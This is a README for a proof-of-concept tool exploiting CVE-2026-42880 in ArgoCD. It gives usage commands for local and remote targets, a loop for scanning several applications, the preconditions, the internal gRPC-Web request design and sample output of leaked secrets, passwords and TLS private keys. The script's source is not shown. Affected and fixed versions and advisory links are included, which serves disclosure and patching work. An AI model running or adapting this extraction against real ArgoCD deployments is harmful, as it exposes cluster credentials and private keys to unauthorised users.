# poc.py — CVE-2026-42880 Secret Extraction Script

Extracts plaintext Kubernetes Secret values from a vulnerable ArgoCD instance
by exploiting the unmasked `ServerSideDiff` gRPC endpoint.

---

## Requirements

- Python 3.6+ (no pip installs — stdlib only)
- Network access to the ArgoCD API
- A valid ArgoCD bearer token (any authenticated user)

---

## Usage

```
python poc.py <host:port> <token> <app-name> <project> [--tls]
```

| Argument | Description |
|---|---|
| `host:port` | ArgoCD API host and port (e.g. `localhost:8080`) |
| `token` | ArgoCD bearer token — the `eyJhbGci...` JWT |
| `app-name` | Name of the ArgoCD Application to target |
| `project` | ArgoCD project the Application belongs to (usually `default`) |
| `--tls` | Use HTTPS. Required when port-forwarding to port 443 (ArgoCD default). Omit only if ArgoCD is running in insecure HTTP mode. |

---

## Examples

**Local minikube lab (port-forwarded to 443):**
```bash
python poc.py localhost:8080 eyJhbGci... demo-app default --tls
```

**Remote ArgoCD instance:**
```bash
python poc.py argocd.example.com:443 eyJhbGci... my-app my-project --tls
```

**Scan multiple applications in a loop:**
```bash
TOKEN="eyJhbGci..."

for APP in app1 app2 app3; do
    echo "=== $APP ==="
    python poc.py localhost:8080 "$TOKEN" "$APP" default --tls
done
```

---

## What It Does

The script performs two API calls per run:

**1. List managed resources**
```
GET /api/v1/applications/<app>/managed-resources
```
Enumerates every Kubernetes resource the Application manages and filters for
`kind: Secret`.

**2. Call ServerSideDiff for each Secret**
```
POST /application.ApplicationService/ServerSideDiff   (gRPC-Web)
```
Sends a minimal Secret manifest that deliberately **omits the `data` field**.
The Kubernetes API server's SSA dry-run returns the current `data` values
(owned by the second field-manager), and ArgoCD returns them unmasked in the
`PredictedLive` field of the response.

---

## Pre-conditions for Extraction to Succeed

Both must be true on the target Application:

| # | Condition | How to check |
|---|---|---|
| 1 | Application annotation `argocd.argoproj.io/compare-options: IncludeMutationWebhook=true` | `kubectl get application <name> -n argocd -o jsonpath='{.metadata.annotations}'` |
| 2 | Target Secret co-owned by a second SSA field-manager (any manager other than `argocd-controller`) | `kubectl get secret <name> -n <ns> -o jsonpath='{.metadata.managedFields[*].manager}'` |

In real clusters, `kube-controller-manager` automatically co-owns every
ServiceAccount token Secret, satisfying condition 2 without any manual steps.

---

## Output

### Secrets leaked
```
[*] Fetching managed resources for app 'demo-app' (project: default) ...
    [+] Found Secret  demo-app/demo-credentials  (type=Opaque)
    [+] Found Secret  demo-app/tls-cert  (type=kubernetes.io/tls)

[*] Attempting ServerSideDiff extraction on 2 secret(s) ...
    (Exploit requires Application annotation: argocd.argoproj.io/compare-options: IncludeMutationWebhook=true)

  [!!!] EXTRACTED  demo-app/demo-credentials  (Opaque)
        3/3 key(s) leaked:
          api-key: sk-live-abcdef1234567890
          db-password: SuperSecretDBPass123!
          jwt-secret: my-jwt-signing-secret-do-not-leak

  [!!!] EXTRACTED  demo-app/tls-cert  (kubernetes.io/tls)
        2/2 key(s) leaked:
          tls.crt: -----BEGIN CERTIFICATE-----\nMIIBpT...
          tls.key: -----BEGIN EC PRIVATE KEY-----\nMHQCAQ...

------------------------------------------------------------
[!!!] CRITICAL: 2 secret(s) with real plaintext values extracted.
```

### Nothing leaked
```
  [-] demo-app/demo-credentials: no plaintext values recovered
      (sole field-manager or annotation not set on app)

[=]  No secrets leaked.  Check that:
     1. The Application has  IncludeMutationWebhook=true
     2. At least one Secret has a second SSA field-manager
```

### Common errors

| Message | Cause | Fix |
|---|---|---|
| `HTTP 307` | Used `http://` instead of `https://` | Add `--tls` flag |
| `HTTP 401` | Token expired or invalid | Re-extract token from browser DevTools |
| `HTTP 403` | Token lacks `get` on Applications | Use a token with at least read-only RBAC |
| `Failed to list managed resources: HTTP 404` | Wrong app name or project | Check with `kubectl get applications -n argocd` |
| `No Secrets found` | App manages no Secrets, or is not synced | Verify app sync status in ArgoCD UI |
| `connection error` | Port-forward dropped | Restart: `kubectl port-forward svc/argocd-server -n argocd 8080:443` |

---

## How the Exploit Works Internally

```
poc.py
 │
 ├─ REST  GET /api/v1/applications/<app>/managed-resources
 │        → finds all Secret resources the Application manages
 │
 └─ for each Secret:
      gRPC-Web POST /application.ApplicationService/ServerSideDiff
      │
      │  Request encodes (protobuf, hand-rolled):
      │    applicationName = <app>
      │    project         = <project>
      │    resourceDiff    = { kind="Secret", namespace=<ns>, name=<name>,
      │                        liveState=<current live JSON>,
      │                        modified=true }
      │    targetState     = { minimal manifest WITHOUT .data field }
      │
      │  Server-side (ArgoCD + Kubernetes):
      │    kubectl apply --server-side --dry-run=server --field-manager=argocd-controller
      │    → kube-controller-manager retains ownership of .data keys
      │    → real values survive in the SSA dry-run response
      │    → removeWebhookMutation() is SKIPPED (IncludeMutationWebhook=true)
      │    → PredictedLive contains real Secret.data — no masking applied
      │
      └─ Response field 1 → repeated ResourceDiff
                  field 5 → targetState (PredictedLive JSON)
                            → parse .data, base64-decode each value
                            → print any value that is not ArgoCD's masking pattern (+++...)
```

---

## Secret Type Handling

| Secret type | Special handling |
|---|---|
| `Opaque` | Target manifest sent with no `data` field |
| `kubernetes.io/tls` | Placeholder `tls.crt` and `tls.key` added (SSA requires both keys present) |
| `kubernetes.io/dockerconfigjson` | Placeholder `.dockerconfigjson: {"auths":{}}` added |
| `kubernetes.io/service-account-token` | `kubernetes.io/*` annotations copied from live state so SSA accepts them |

---

## Affected Versions

| Branch | Vulnerable | Fixed |
|---|---|---|
| v3.3.x | 3.3.0-rc1 through 3.3.8 | **3.3.9** |
| v3.2.x | 3.2.0 through 3.2.10 | **3.2.11** |

---

## References

- [GHSA-3v3m-wc6v-x4x3](https://github.com/argoproj/argo-cd/security/advisories/GHSA-3v3m-wc6v-x4x3) — GitHub Security Advisory
- [CVE-2026-42880](https://nvd.nist.gov/vuln/detail/CVE-2026-42880) — NVD entry
- [Endor Labs analysis](https://www.endorlabs.com/vulnerability/cve-2026-42880) — detailed write-up with PoC
